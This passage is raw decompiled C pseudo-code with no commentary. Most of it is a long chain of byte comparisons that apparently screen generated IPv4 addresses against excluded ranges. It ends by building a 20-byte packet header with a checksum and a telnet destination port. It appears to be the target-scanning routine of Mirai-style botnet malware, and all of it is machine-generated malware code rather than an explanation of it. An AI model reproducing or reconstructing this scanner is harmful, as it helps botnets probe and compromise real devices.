          bVar4 = uVar27 == 0x62;
          bVar57 = uVar27 == 0x9a;
          if (uVar53 == 0x92 && (bVar57 || (bVar4 || (uVar27 == 0x11 || bVar3)))) goto LAB_00017454;
        }
        bVar9 = uVar53 == 0x92;
        bVar62 = uVar53 == 0x93;
        if ((uVar27 == 0x9f && bVar62) || (uVar53 == 0x94 && uVar27 == 0x72)) goto LAB_00017454;
        bVar66 = (uVar27 - 0x7d & 0xf7) == 0;
        uVar54 = uVar27 + 0x6b & 0xff;
        uVar60 = (uint)(uVar53 == 0x96);
        if (uVar54 < 0x1e) {
          local_768 = -0x20000042 >> uVar54 & 1U ^ 1;
          bVar5 = (uVar27 & 0xf7) == 0x95;
LAB_000189c0:
          if (((bool)(uVar53 == 0x96 & (bVar66 | uVar27 == 0x90 | bVar5))) ||
             (bVar66 = uVar27 == 0xe5, uVar53 == 0x98 && (uVar27 == 0x52 || bVar66)))
          goto LAB_00017454;
        }
        else {
          uVar54 = uVar27 + 0x48 & 0xff;
          bVar5 = (uVar27 & 0xf7) == 0x95;
          local_768 = 0;
          if (0xc < uVar54) goto LAB_000189c0;
          if ((uVar60 & ((uint)bVar66 | -0x1042 >> uVar54 & 1U ^ 1 | (uint)(uVar27 == 0x90 || bVar5)
                        )) != 0) goto LAB_00017454;
          bVar66 = false;
        }
        if ((uVar53 == 0x9d && (uVar27 == 0xd9 || uVar27 == 0xca)) ||
           (uVar53 == 0xa1 && uVar27 == 0x7c)) goto LAB_00017454;
        uVar54 = (uint)(uVar53 == 0xa2);
        uVar63 = uVar54;
        if (uVar27 != 0x20) {
          uVar63 = 0;
        }
        if (uVar63 != 0) goto LAB_00017454;
        if (uVar27 == 0x60) {
          local_768 = 1;
        }
        uVar63 = (uint)(uVar53 == 0x9b);
        if ((uVar63 & local_768) != 0) goto LAB_00017454;
        uVar65 = (uint)(uVar53 == 0xa4);
        uVar2 = uVar65;
        if (uVar27 != 0x9e) {
          uVar2 = 0;
        }
        if (((uVar2 != 0) || (uVar53 == 0x9c && uVar27 == 9)) || (uVar27 == 0x2c && uVar53 == 0xa7))
        goto LAB_00017454;
        uVar2 = (uint)(uVar27 == 0x44);
        if (uVar53 == 0xa8 && (uVar27 == 0x66 || (uVar27 == 0x44 || uVar27 == 0x55)))
        goto LAB_00017454;
        uVar55 = (uint)(uVar27 == 0x3b);
        if (uVar53 != 0xcb) {
          uVar55 = 0;
        }
        if (((uVar55 != 0) || (uVar53 == 0xcc && uVar27 == 0x22)) ||
           (bVar5 = uVar53 == 0xcf, uVar27 == 0x1e && bVar5)) goto LAB_00017454;
        bVar67 = uVar27 - 0x37 == 1;
        if (uVar27 - 0x37 < 2) {
          bVar67 = uVar53 == 0x75;
        }
        bVar6 = uVar27 == 0x37;
        if (((bVar67) || (uVar27 == 0xeb && uVar53 == 0x50)) ||
           ((uVar27 == 0x78 && bVar5 || (uVar27 == 0x23 && uVar53 == 0xd1)))) goto LAB_00017454;
        bVar67 = uVar53 == 0x40;
        bVar13 = uVar27 == 0x46 && bVar67;
        if (bVar13) goto LAB_00017454;
        bVar1 = 0xf < uVar27;
        bVar7 = uVar53 == 0xac;
        bVar12 = bVar7 && bVar1;
        local_754 = uVar27;
        if (bVar7 && bVar1) {
          if (uVar27 < 0x20) goto LAB_00017454;
          bVar12 = false;
          bVar10 = bVar13;
LAB_00017890:
          bVar11 = 0x3f < uVar27;
          bVar52 = uVar53 == 0x80 && 0x22 < uVar27;
          if (uVar53 != 0x80 || 0x22 >= uVar27) {
LAB_00018dc4:
            bVar52 = 0x22 < uVar27;
            if (uVar27 < 0x16 || uVar53 != 0x81) {
              local_750 = (uint)(uVar53 == 0x82);
              if (uVar27 < 0x28) {
                local_750 = 0;
              }
              bVar56 = bVar11;
              if (local_750 == 0) goto LAB_00018f50;
              if (0xa7 < uVar27) {
LAB_00018e88:
                local_758 = (uint)(uVar53 == 0x8a);
                local_768 = local_758;
                if (uVar27 < 0xd) {
                  local_768 = 0;
                }
                if (local_768 == 0) {
LAB_00018f8c:
                  uVar59 = (uint)(uVar53 == 0x8b);
                  local_768 = uVar59;
                  if (uVar27 < 0x1f) {
                    local_768 = 0;
                  }
                  if (local_768 == 0) goto LAB_00019060;
                  local_760 = local_768;
                  local_754 = local_768;
                  if (0x8e < uVar27) {
LAB_00018fc0:
                    if (!(bool)(bVar52 & (uVar27 < 0x2b && bVar62))) goto LAB_00018fd4;
                  }
                }
                else if (0xc1 < uVar27) {
                  local_754 = 0;
                  local_760 = local_768;
                  local_73c = local_768;
                  goto LAB_00018ec8;
                }
              }
            }
            else if (uVar27 == 0xff) {
              local_750 = 1;
              uVar55 = local_750;
              goto LAB_00018df0;
            }
            goto LAB_00017454;
          }
          if (uVar27 < 0xed) goto LAB_00017454;
LAB_000178bc:
          local_750 = (uint)(4 < uVar27);
          if (uVar53 != 0x86) {
            local_750 = 0;
          }
          uVar55 = (uint)(4 < uVar27);
          if (local_750 != 0) {
            if (0xea < uVar27) {
              uVar59 = 0;
              local_758 = 0;
              if (uVar27 != 0) {
                local_754 = 1;
              }
              goto LAB_00017900;
            }
            goto LAB_00017454;
          }
LAB_00018df0:
          local_750 = uVar55;
          local_760 = (uint)(uVar53 == 0x88);
          if (uVar27 < 0xb1) {
            local_760 = 0;
          }
          if (local_760 == 0) goto LAB_00018e88;
          if (uVar27 < 0xdf) goto LAB_00017454;
          local_754 = 0;
          local_768 = (uint)(0x2c < uVar27);
          local_73c = 0;
LAB_00018e34:
          bVar56 = 0x62 < uVar27 && uVar53 == 0x90;
          if (bVar56) {
            if (0xfc < uVar27) goto LAB_00017970;
            goto LAB_00017454;
          }
LAB_00018ec8:
          bVar56 = 0xa4 < uVar27 && bVar9;
          if (0xa4 >= uVar27 || !bVar9) {
            local_758 = local_73c;
            goto LAB_00018fc0;
          }
          if (uVar27 == 0xa5) goto LAB_00017454;
        }
        else {
          bVar56 = 0x3f < uVar27;
          bVar11 = uVar53 == 100 && bVar56;
          if (bVar11) {
            if (0x7e < uVar27) {
              bVar10 = false;
              goto LAB_00018dc4;
            }
            goto LAB_00017454;
          }
          bVar10 = uVar53 == 0xa9;
          if (bVar10 && uVar27 == 0xfe) goto LAB_00017454;
          bVar11 = uVar53 == 0xc6;
          bVar12 = 0x11 < uVar27 && bVar11;
          if (bVar12) {
            if (0x13 < uVar27) {
              if (uVar27 < 0x23) {
                bVar52 = false;
              }
              else {
                bVar52 = true;
              }
LAB_00018f50:
              uVar55 = (uint)(2 < uVar27);
              local_750 = uVar55;
              if (uVar53 != 0x83) {
                local_750 = 0;
              }
              bVar11 = bVar56;
              if (local_750 == 0) goto LAB_0001902c;
              if (0xfa < uVar27) {
                local_758 = (uint)(uVar53 == 0x8a);
                goto LAB_00018f8c;
              }
            }
            goto LAB_00017454;
          }
          bVar52 = 0x44 < uVar27 && bVar67;
          bVar12 = bVar11;
          if (0x44 >= uVar27 || !bVar67) goto LAB_00017890;
          if (uVar27 < 0xe3) goto LAB_00017454;
          bVar11 = bVar56;
          if (uVar27 < 3) {
            uVar55 = 0;
          }
          else {
            uVar55 = 1;
          }
LAB_0001902c:
          if (uVar53 != 0x84) {
            uVar55 = 0;
          }
          if (uVar55 == 0) goto LAB_000178bc;
          if (uVar27 < 0xfb) goto LAB_00017454;
          local_758 = 0;
          uVar59 = (uint)(uVar53 == 0x8b);
          local_750 = uVar55;
LAB_00019060:
          if (uVar27 != 0) {
            local_754 = 1;
          }
          if (uVar53 == 0x8c) {
            local_768 = local_754 & 1;
          }
          else {
            local_768 = 0;
          }
          if (local_768 == 0) {
LAB_00017900:
            local_768 = (uint)(0x2c < uVar27);
            uVar55 = local_768;
            if (uVar53 != 0x8f) {
              uVar55 = 0;
            }
            if (uVar55 == 0) {
              local_760 = local_754;
              local_73c = local_758;
              local_754 = uVar59;
              goto LAB_00018e34;
            }
            if (uVar27 < 0xe9) goto LAB_00017454;
            local_760 = local_754;
            local_768 = uVar55;
            local_754 = uVar59;
          }
          else {
            local_760 = local_768;
            local_754 = uVar59;
            if (uVar27 < 0xcb) goto LAB_00017454;
LAB_00018fd4:
            if (uVar27 - 0x67 < 2 && bVar62) goto LAB_00017454;
          }
          bVar56 = 0x66 < uVar27;
          if ((uVar27 + 0x58 & 0xff) < 2 && bVar62) goto LAB_00017454;
          local_73c = local_758;
LAB_00017970:
          if ((uVar27 + 0x3a & 0xff) < 2 && bVar62) goto LAB_00017454;
        }
        if (uVar27 < 0xee || !bVar62) {
          if (uVar27 < 0x71) {
            uVar60 = 0;
          }
          if (uVar60 != 0) {
            if (0x72 < uVar27) goto LAB_000179c4;
            goto LAB_00017454;
          }
          if (0x96 < uVar27 && uVar53 == 0x98) {
            if (0x9a < uVar27) goto LAB_000179c4;
            goto LAB_00017454;
          }
          if (uVar27 < 0x15 || uVar53 != 0x99) {
            uVar60 = uVar63;
            if (9 < uVar27) {
              uVar60 = 0;
            }
            if ((local_750 & uVar60) == 0) goto LAB_000179a8;
            goto LAB_00017454;
          }
          if (uVar27 < 0x20) goto LAB_00017454;
LAB_00019514:
          uVar60 = (uint)(uVar53 == 0x9e);
          uVar63 = uVar60;
          if (0x14 < uVar27) {
            uVar63 = 0;
          }
          if ((local_760 & uVar63) != 0) goto LAB_00017454;
          if (uVar27 < 0xeb) {
            uVar60 = 0;
          }
          if (uVar60 == 0) {
            bVar62 = 0x77 < uVar27 && uVar53 == 0x9f;
            if (0x77 >= uVar27 || uVar53 != 0x9f) goto LAB_000179f0;
            if (uVar27 == 0x78) goto LAB_00017454;
LAB_00019470:
            bVar52 = uVar53 == 0xa3;
            uVar60 = uVar65;
            if (0x31 < uVar27) {
              uVar60 = 0;
            }
            if ((local_768 & uVar60) != 0) goto LAB_00017454;
          }
          else {
            if (uVar27 < 0xf7) goto LAB_00017454;
LAB_000179f0:
            bVar62 = uVar53 == 0x9f;
            if (uVar27 < 0x84 || uVar53 != 0xa0) goto LAB_000192ac;
            if (uVar27 < 0x97) goto LAB_00017454;
            bVar52 = false;
          }
          uVar60 = uVar65;
          if (uVar27 < 0xd9) {
            uVar60 = 0;
          }
          if (uVar60 == 0) goto LAB_000192d0;
          if (uVar27 < 0xe9) goto LAB_00017454;
          bVar10 = false;
LAB_00017a40:
          bVar8 = uVar53 == 0x68;
          bVar13 = bVar1 && bVar8;
          if (!bVar1 || !bVar8) {
            local_758 = (uint)(uVar53 == 0xbc);
            uVar60 = local_758;
            if (uVar27 != 0xa6) {
              uVar60 = 0;
            }
            bVar13 = bVar8;
            if (uVar60 == 0) {
LAB_00019328:
              uVar60 = local_758;
              if (uVar27 != 0xe2) {
                uVar60 = 0;
              }
              if (uVar60 == 0) goto LAB_00019340;
            }
            goto LAB_00017454;
          }
          if (uVar27 < 0x1f) goto LAB_00017454;
          if (uVar27 != 0xcb) {
            bVar62 = false;
          }
          if (bVar62) goto LAB_00017454;
          local_758 = 0;
        }
        else {
          if (uVar27 != 0xff) goto LAB_00017454;
LAB_000179a8:
          uVar60 = uVar63;
          if (0xe < uVar27 - 0x4a) {
            uVar60 = 0;
          }
          if (uVar60 != 0) goto LAB_00017454;
LAB_000179c4:
          if (uVar27 < 0xd5) {
            uVar63 = 0;
          }
          if (uVar63 != 0) {
            if (0xdd < uVar27) goto LAB_000179f0;
            goto LAB_00017454;
          }
          if (uVar27 < 0x96 || uVar53 != 0x9d) goto LAB_00019514;
          bVar62 = false;
          if (uVar27 < 0x9a) goto LAB_00017454;
LAB_000192ac:
          if (0xdf < uVar27 && bVar67) {
            if (0xe2 < uVar27) {
              bVar52 = false;
LAB_000192d0:
              if (uVar27 < 0xfc) {
                bVar10 = false;
              }
              bVar8 = bVar52;
              if (bVar10) {
LAB_000192e8:
                bVar52 = bVar8;
                if (uVar27 < 0xfe) goto LAB_00017454;
                if (uVar53 == 0xcd) {
                  uVar60 = local_760 & 1;
                }
                else {
                  uVar60 = 0;
                }
                bVar10 = uVar53 == 199;
                if (uVar60 == 0) goto LAB_000193f0;
              }
              else {
                bVar10 = uVar53 == 199;
                if (0x78 < uVar27 && bVar10) {
                  if (uVar27 < 0xfe) goto LAB_00017454;
                  bVar13 = false;
                  bVar10 = 0x78 < uVar27 && bVar10;
                }
                else {
                  if (uVar53 == 0xcd) {
                    uVar60 = local_760 & 1;
                  }
                  else {
                    uVar60 = 0;
                  }
                  if (uVar60 == 0) goto LAB_000193f0;
                  if (uVar27 < 0x76) goto LAB_00017454;
                }
              }
              local_758 = (uint)(uVar53 == 0xbc);
              goto LAB_00019328;
            }
            goto LAB_00017454;
          }
          if ((uVar54 & local_768) != 0) {
            if (0x2e < uVar27) {
              bVar52 = false;
              goto LAB_000192d0;
            }
            goto LAB_00017454;
          }
          bVar52 = 0xcc < uVar27 && uVar53 == 0xa3;
          if (0xcc >= uVar27 || uVar53 != 0xa3) goto LAB_00019470;
          if (uVar27 < 0xcf) goto LAB_00017454;
          if (uVar27 < 0xfc) {
            bVar10 = false;
          }
          bVar8 = bVar10;
          if (bVar10) goto LAB_000192e8;
          bVar10 = false;
LAB_000193f0:
          if (uVar27 < 0x3c || !bVar5) goto LAB_00017a40;
          if (uVar27 < 0x3e) goto LAB_00017454;
          local_758 = 0;
LAB_00019340:
          if (uVar27 != 0xcb) {
            bVar62 = false;
          }
          if (bVar62) goto LAB_00017454;
          if (uVar27 != 0xf3) {
            uVar54 = 0;
          }
          if ((uVar54 != 0) || (bVar6 && uVar53 == 0x2d)) goto LAB_00017454;
        }
        bVar62 = uVar53 == 0xb2;
        if ((bVar62 && uVar27 == 0x3e) || ((bool)(bVar13 & (uVar27 == 0xec || uVar27 == 0x83))))
        goto LAB_00017454;
        bVar1 = uVar53 == 0x6b;
        if (bVar1 && uVar27 == 0xaa) goto LAB_00017454;
        uVar60 = uVar2;
        if (uVar27 == 0xc5) {
          uVar60 = 1;
        }
        if (((local_73c & uVar60) != 0) || ((uVar27 == 0x3b & local_754) != 0)) goto LAB_00017454;
        uVar60 = (uVar23 << 8) >> 0x18;
        local_710 = 0;
        if (uVar27 == 0xb9 && bVar9) {
          bVar8 = false;
          if ((uVar60 ^ 0x80) < 0x3f) goto LAB_00017454;
LAB_00017b4c:
          bVar9 = bVar12;
          if (uVar27 != 0xd3) {
            bVar9 = false;
          }
          if (bVar9) {
            if (0x1e < uVar60 - 0x60) goto LAB_00017b84;
            goto LAB_00017454;
          }
LAB_0001989c:
          if ((bool)(bVar5 & bVar57)) {
            if (0x3e < (uVar60 + 0x40 & 0xff)) {
              bVar57 = false;
              goto LAB_000198c0;
            }
            goto LAB_00017454;
          }
LAB_0001995c:
          bVar57 = uVar27 == 0x8b && uVar53 == 0x25;
          if (bVar57) {
            if (0x1d < uVar60 - 1) goto LAB_0001998c;
            goto LAB_00017454;
          }
LAB_00019a38:
          bVar57 = uVar53 == 0x25;
          bVar9 = bVar8;
          if (uVar27 != 0xcf || uVar53 != 0x43) goto LAB_00019b14;
          if (uVar60 - 0x40 < 0x1f) goto LAB_00017454;
LAB_00019a68:
          bVar5 = bVar67 && uVar27 == 0xed;
          if (bVar5) {
            if (10 < uVar60 - 0x20) {
              bVar58 = false;
LAB_00019aa4:
              bVar9 = uVar53 == 0xd0;
              bVar14 = bVar6 && uVar53 == 0x42;
              if (!bVar6 || uVar53 != 0x42) goto LAB_00019710;
              if (0x1e < (uVar60 ^ 0x80)) {
                bVar5 = false;
                goto LAB_000197b8;
              }
            }
            goto LAB_00017454;
          }
LAB_00019b44:
          bVar5 = uVar27 == 0xed;
          bVar9 = uVar53 == 0xb9;
          bVar58 = uVar27 == 0x5c && bVar9;
          if (uVar27 != 0x5c || !bVar9) goto LAB_00017bb8;
          if ((uVar60 + 0x24 & 0xff) < 3) goto LAB_00017454;
          bVar9 = false;
LAB_00019710:
          bVar14 = uVar53 == 0x42;
          if (uVar27 == 0x3f && uVar53 == 0x2d) {
            if (0x7d < uVar60 - 1) {
              bVar5 = false;
              goto LAB_00019738;
            }
            goto LAB_00017454;
          }
LAB_00017c00:
          bVar14 = uVar53 == 0x42;
          if (uVar53 != 0xd8) {
            bVar5 = false;
          }
          if (!bVar5) goto LAB_00019780;
          if ((uVar60 ^ 0x80) < 0x1f) goto LAB_00017454;
          bVar6 = bVar58;
          if (uVar27 != 0xb) {
            bVar6 = false;
          }
          bVar5 = uVar27 == 0x3d;
          if (!bVar6) goto LAB_00019738;
LAB_00017c40:
          bVar5 = bVar14;
          if (uVar27 != 0x97) {
            bVar5 = false;
          }
          if (bVar5) {
            if (1 < (uVar60 + 0x77 & 0xff)) goto LAB_00017c7c;
            goto LAB_00017454;
          }
          if (uVar27 == 0x5e && bVar67) {
            if (0x11 < (uVar60 + 0x13 & 0xff)) goto LAB_00019c94;
            goto LAB_00017454;
          }
          if (uVar53 == 0x3f && uVar27 == 0xfb) {
            if (1 < uVar60 - 0x13) {
              uVar54 = (uint)(uVar27 == 0xd1);
              goto LAB_00019ce8;
            }
            goto LAB_00017454;
          }
LAB_00019910:
          bVar5 = bVar14;
          if (uVar53 != 0x46 || uVar27 != 0x2a) goto LAB_00019834;
          if (uVar60 - 0x49 < 2) goto LAB_00017454;
LAB_00019928:
          bVar5 = bVar14;
          if (uVar53 == 0x95 && uVar27 == 0xca) goto LAB_00017454;
LAB_00019860:
          if (uVar53 != 0x97) {
            bVar3 = false;
          }
          if (bVar3) goto LAB_00017454;
LAB_00017ca0:
          if (uVar27 != 0x84) {
            uVar65 = 0;
          }
          bVar14 = bVar5;
          if (uVar65 != 0) goto LAB_00017454;
        }
        else {
          bVar9 = uVar27 == 0x2f;
          bVar8 = (bool)(bVar9 & bVar52);
          if (bVar8) {
            if (uVar60 != 10) goto LAB_0001989c;
            goto LAB_00017454;
          }
          if (uVar53 == 0xae && uVar27 == 0x8a) {
            if (0x7d < uVar60 - 1) goto LAB_0001995c;
            goto LAB_00017454;
          }
          bVar58 = bVar68;
          if (uVar27 != 0xf1) {
            bVar58 = false;
          }
          bVar8 = bVar9;
          if (bVar58) {
            if (0x7e < (uVar60 ^ 0x80)) goto LAB_00019a38;
            goto LAB_00017454;
          }
          bVar58 = bVar12;
          if (uVar27 != 199) {
            bVar58 = false;
          }
          if (!bVar58) goto LAB_00017b4c;
          if (uVar60 - 0x40 < 0x3f) goto LAB_00017454;
LAB_00019b14:
          bVar57 = uVar53 == 0x25;
          bVar8 = bVar9;
          if (uVar27 == 0xcd && uVar53 == 0x43) {
            if (0x3e < (uVar60 ^ 0x80)) goto LAB_00019b44;
            goto LAB_00017454;
          }
LAB_00017b84:
          bVar57 = uVar53 == 0x25;
          if (uVar27 == 0xf0 && uVar53 == 0x50) {
            if ((uVar60 ^ 0x80) < 0xf) goto LAB_00017454;
            bVar5 = false;
            bVar9 = uVar53 == 0xb9;
LAB_00017bb8:
            bVar58 = bVar9;
            bVar9 = bVar13;
            if (uVar27 != 0xee) {
              bVar9 = false;
            }
            if (bVar9) {
              if (0x3e < (uVar60 ^ 0x80)) {
                bVar9 = uVar53 == 0xd0;
                goto LAB_00017c00;
              }
              goto LAB_00017454;
            }
            if (uVar27 != 0xde || uVar53 != 0xd1) goto LAB_000199b8;
            if (uVar60 - 1 < 0x1e) goto LAB_00017454;
            bVar14 = false;
            bVar9 = false;
LAB_00019780:
            if (uVar53 == 0x6c && uVar27 == 0x3d) goto LAB_00017454;
          }
          else {
LAB_000198c0:
            if (uVar53 == 0x52 && uVar27 == 0xc4) {
              if (0xd < uVar60 - 1) {
                bVar5 = false;
                bVar9 = bVar5;
                goto LAB_00017bb8;
              }
              goto LAB_00017454;
            }
LAB_0001998c:
            if (uVar53 != 0x5f || uVar27 != 0x55) goto LAB_00019a68;
            if (uVar60 - 8 < 0x37) goto LAB_00017454;
            bVar5 = false;
            bVar58 = bVar5;
LAB_000199b8:
            bVar9 = uVar27 == 0xa7 && uVar53 == 0xd0;
            if (uVar27 != 0xa7 || uVar53 != 0xd0) goto LAB_00019aa4;
            if ((uVar60 + 0x18 & 0xff) < 0x14) goto LAB_00017454;
            bVar14 = false;
          }
          bVar5 = uVar27 == 0x3d;
          if (uVar27 == 0x4c && uVar53 == 0x2d) goto LAB_00017454;
LAB_000197b8:
          bVar6 = bVar58;
          if (uVar27 != 0xb) {
            bVar6 = false;
          }
          if (bVar6) {
            if ((3 < (uVar60 + 0x70 & 0xff)) && ((!bVar5 || (2 < (uVar60 + 0x78 & 0xff)))))
            goto LAB_00017c40;
            goto LAB_00017454;
          }
LAB_00019738:
          if ((bool)(uVar27 == 0x38 & bVar58)) {
            if (1 < uVar60 - 0x15) goto LAB_00017c40;
            goto LAB_00017454;
          }
          if (!(bool)(bVar5 & bVar58)) {
            if (!(bool)(uVar27 == 0x3e & bVar58)) goto LAB_00019810;
            if (3 < (uVar60 + 0x45 & 0xff)) goto LAB_00019910;
            goto LAB_00017454;
          }
          if ((uVar60 + 0x78 & 0xff) < 3) goto LAB_00017454;
LAB_00019810:
          bVar5 = bVar14;
          if (uVar27 != 0x96) {
            bVar5 = false;
          }
          if (!bVar5) goto LAB_00017c40;
          if (uVar60 - 0x78 < 0x5f) goto LAB_00017454;
LAB_00019834:
          if (uVar27 == 0x5b && uVar53 == 0x4a) {
            if (1 < uVar60 - 0x71) goto LAB_00019860;
            goto LAB_00017454;
          }
LAB_00017c7c:
          bVar14 = bVar5;
          if (uVar27 == 0xc9 && uVar53 == 0x4a) {
            if (1 < uVar60 - 0x38) {
              local_710 = 0;
              goto LAB_00017ca0;
            }
            goto LAB_00017454;
          }
LAB_00019c94:
          local_710 = uVar27 == 0xd1 & local_758;
          uVar54 = (uint)(uVar27 == 0xd1);
          if (local_710 == 0) {
LAB_00019ce8:
            local_710 = uVar54;
            uVar54 = local_758;
            if (uVar27 != 0xa5) {
              uVar54 = 0;
            }
            if (uVar54 == 0) goto LAB_00019928;
            goto LAB_00017454;
          }
          if (uVar60 - 0x30 < 5) goto LAB_00017454;
        }
        if (((((uVar53 == 0xb0 && uVar27 == 0x1f) || (uVar27 == 0x72 && uVar53 == 0xa7)) ||
             (uVar27 - 0x20 < 2 && bVar62)) ||
            (((bool)((uVar27 & 0x7f) == 0x3b & bVar57) || (uVar53 == 0x2e && uVar27 == 0x69)))) ||
           ((uVar53 == 0x33 && (uVar27 == 0xff || uVar27 == 0xfe) ||
            ((uVar53 == 5 && (uVar27 == 0x27 || (uVar27 == 0x87 || uVar27 == 0xc4)) ||
             (uVar53 == 0x5b && uVar27 == 0x86)))))) goto LAB_00017454;
        if (uVar27 != 200) {
          bVar13 = false;
        }
        if (bVar13) {
          if ((uVar60 ^ 0x80) < 0x1f) goto LAB_00017454;
LAB_00017d84:
          bVar3 = bVar68;
          if (uVar27 != 0x6f) {
            bVar3 = false;
          }
          if (bVar3) {
            if ((uVar60 ^ 0x80) < 0xf) goto LAB_00017454;
LAB_00017da4:
            if ((bool)(bVar66 & bVar10)) {
              uVar54 = uVar60 + 8 & 0xff;
              goto joined_r0x00017dc0;
            }
            bVar68 = bVar10;
            if (uVar27 != 0x24) {
              bVar68 = false;
            }
            if (bVar68) {
              if (2 < (uVar60 + 0x24 & 0xff)) goto LAB_00019bec;
              goto LAB_00017454;
            }
LAB_00019668:
            if (uVar27 != 0x3a) {
              bVar10 = false;
            }
            if (!bVar10) goto LAB_000196ec;
            if ((uVar60 + 0x48 & 0xff) < 3) goto LAB_00017454;
LAB_00019690:
            if (uVar53 != 0x62 || uVar27 != 0x8e) goto LAB_00017de8;
            if ((uVar60 + 0x30 & 0xff) < 0xf) goto LAB_00017454;
          }
          else {
LAB_000195f8:
            bVar3 = bVar68;
            if (uVar27 != 0xfc) {
              bVar3 = false;
            }
            if (bVar3) {
              if (0xe < (uVar60 + 0x30 & 0xff)) goto LAB_00017da4;
              goto LAB_00017454;
            }
LAB_00019648:
            if (uVar27 != 0x28) {
              bVar68 = false;
            }
            if (bVar68) {
              if (2 < uVar60 - 0x38) goto LAB_00019668;
              goto LAB_00017454;
            }
LAB_000196c8:
            if (uVar27 != 8) {
              bVar12 = false;
            }
            if (!bVar12) goto LAB_00019d2c;
            if (uVar60 - 0x51 < 0xe) goto LAB_00017454;
LAB_000196ec:
            if (uVar53 != 0xce || uVar27 != 0xdc) goto LAB_00017dc4;
            if ((uVar60 + 0x54 & 0xff) < 3) goto LAB_00017454;
LAB_00017de8:
            if (uVar27 < 0x14 || !bVar1) goto LAB_000190dc;
            if (uVar27 < 0x18) goto LAB_00017454;
          }
LAB_00017e08:
          if ((bool)(bVar11 & (uVar27 < 0x5f && uVar53 == 0x36))) goto LAB_00017454;
          if (uVar27 < 0x90 || uVar53 != 0x36) {
LAB_00019100:
            if (7 < uVar27 - 0x34 || uVar53 != 0xd) goto LAB_00019124;
            goto LAB_00017454;
          }
          if (uVar27 != 0xff) goto LAB_00017454;
LAB_00017e48:
          if (uVar27 != 0xac) {
            bVar52 = false;
          }
          if (bVar52) goto LAB_00017454;
          if (uVar27 < 0xf || uVar53 != 0x33) goto LAB_00019140;
          if (uVar27 != 0xff) goto LAB_00017454;
LAB_00017e78:
          if (uVar27 < 0x5e || uVar53 != 0x17) {
LAB_00019158:
            if (0x3d < uVar27 && bVar62) goto LAB_00017e9c;
LAB_00019170:
            if (uVar27 < 0xb6 || uVar53 != 0x6a) goto LAB_0001923c;
            if (0xbc < uVar27) {
LAB_00019194:
              if (uVar53 != 0xc1 || uVar27 != 0xa4) goto LAB_000191a0;
            }
            goto LAB_00017454;
          }
          if (uVar27 < 0x6d) goto LAB_00017454;
LAB_00017e9c:
          if (uVar27 < 0x61 || uVar53 != 0x57) {
            uVar60 = (uint)(uVar53 == 0x56);
            if (uVar27 != 0xd0) {
              uVar60 = 0;
            }
            if ((uVar60 == 0) && ((uVar53 == 0x56 & local_710) == 0)) goto LAB_00019194;
            goto LAB_00017454;
          }
          if (uVar27 < 99) goto LAB_00017454;
        }
        else {
          if (uVar27 == 0x98 && bVar1) {
            if (0xe < uVar60 - 0x60) goto LAB_000195f8;
            goto LAB_00017454;
          }
          if (uVar27 == 0xb5 && bVar1) {
            if (0x1c < (uVar60 + 0x60 & 0xff)) goto LAB_00019648;
            goto LAB_00017454;
          }
          if ((bool)(bVar7 & bVar4)) {
            if (0x1e < uVar60 - 0x40) goto LAB_000196c8;
            goto LAB_00017454;
          }
          if (uVar53 != 0xb8 || uVar27 != 0xaa) goto LAB_00017d84;
          if ((uVar60 + 0x10 & 0xff) < 0xf) goto LAB_00017454;
LAB_00019d2c:
          bVar68 = bVar10;
          if (uVar27 != 0x74) {
            bVar68 = false;
          }
          if (!bVar68) goto LAB_00017da4;
          uVar54 = uVar60 - 0x70;
joined_r0x00017dc0:
          if (uVar54 < 7) goto LAB_00017454;
LAB_00017dc4:
          bVar68 = bVar9;
          if (uVar27 != 0x4e) {
            bVar68 = false;
          }
          if (bVar68) {
            if (2 < uVar60 - 0x28) goto LAB_00017de8;
            goto LAB_00017454;
          }
          if (uVar27 != 0x5d) {
            bVar9 = false;
          }
          if (bVar9) {
            if (uVar60 == 0xc0) goto LAB_00017454;
          }
          else {
LAB_00019bec:
            if (uVar27 != 0x47) {
              bVar14 = false;
            }
            if (!bVar14) goto LAB_00019690;
            if ((uVar60 + 0x10 & 0xff) < 0xf) goto LAB_00017454;
          }
          if (0x13 < uVar27 && bVar1) goto LAB_00017e08;
LAB_000190dc:
          if (0x9e < uVar27 && uVar53 == 0x23) {
            if (0xb6 < uVar27) goto LAB_00019100;
            goto LAB_00017454;
          }
          uVar54 = (uint)(uVar53 == 0x34);
          uVar63 = uVar54;
          if (0x5e < uVar27) {
            uVar63 = 0;
          }
          if ((local_760 & uVar63) != 0) goto LAB_00017454;
          if (uVar27 < 0x5f) {
            uVar54 = 0;
          }
          if (uVar54 == 0) goto LAB_00017e08;
          if (uVar27 != 0xff) goto LAB_00017454;
          if (uVar53 == 0x36) goto LAB_00017e48;
LAB_00019124:
          if (uVar27 < 0x70 || uVar53 != 0xd) goto LAB_00017e48;
          if (uVar27 < 0x73) goto LAB_00017454;
LAB_00019140:
          if (uVar53 == 0x4f && uVar27 == 0x79) {
            if (0x7e < (uVar60 ^ 0x80)) goto LAB_00019158;
            goto LAB_00017454;
          }
          if (uVar53 != 0xd4) {
            bVar8 = false;
          }
          if (bVar8) {
            if (0x1e < (uVar60 + 0x20 & 0xff)) goto LAB_00019170;
            goto LAB_00017454;
          }
          if (uVar53 != 0x59 || uVar27 != 0x22) {
            if (uVar27 < 0xd8 || uVar53 != 0xdb) goto LAB_00017e78;
            if (0xe6 < uVar27) goto LAB_00017e9c;
            goto LAB_00017454;
          }
          if (uVar60 == 0x60) goto LAB_00017454;
LAB_0001923c:
          if (uVar27 < 0xf5 || uVar53 != 0x22) goto LAB_00017e9c;
          if (uVar27 != 0xff) goto LAB_00017454;
LAB_000191a0:
          if (uVar53 != 0x78) {
            bVar56 = false;
          }
          if (bVar56) {
            if (0x6b < uVar27) goto LAB_00017ef0;
            goto LAB_00017454;
          }
        }
        if (((uVar2 & local_758) != 0) || (uVar53 == 0xe0 || uVar53 == 0x4e && uVar27 == 0x2e))
        goto LAB_00017454;
LAB_00017ef0:
        uVar26 = htonl(uVar23 << 0x18 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8
                       | uVar23 >> 0x18);
        pvVar45 = (void *)(iVar19 + 0x17f08);
        *(uint32_t *)(iVar19 + 0x17f18) = uVar26;
        *(undefined2 *)(iVar19 + 0x17f12) = 0;
        uVar16 = checksum_generic(pvVar45,0x14);
        *(undefined2 *)(iVar19 + 0x17f12) = uVar16;
        uVar15 = htons(0x17);
        *(uint16_t *)(iVar19 + 0x17f1e) = uVar15;
        *(undefined4 *)(iVar19 + 0x17f20) = *(undefined4 *)(iVar19 + 0x17f18);
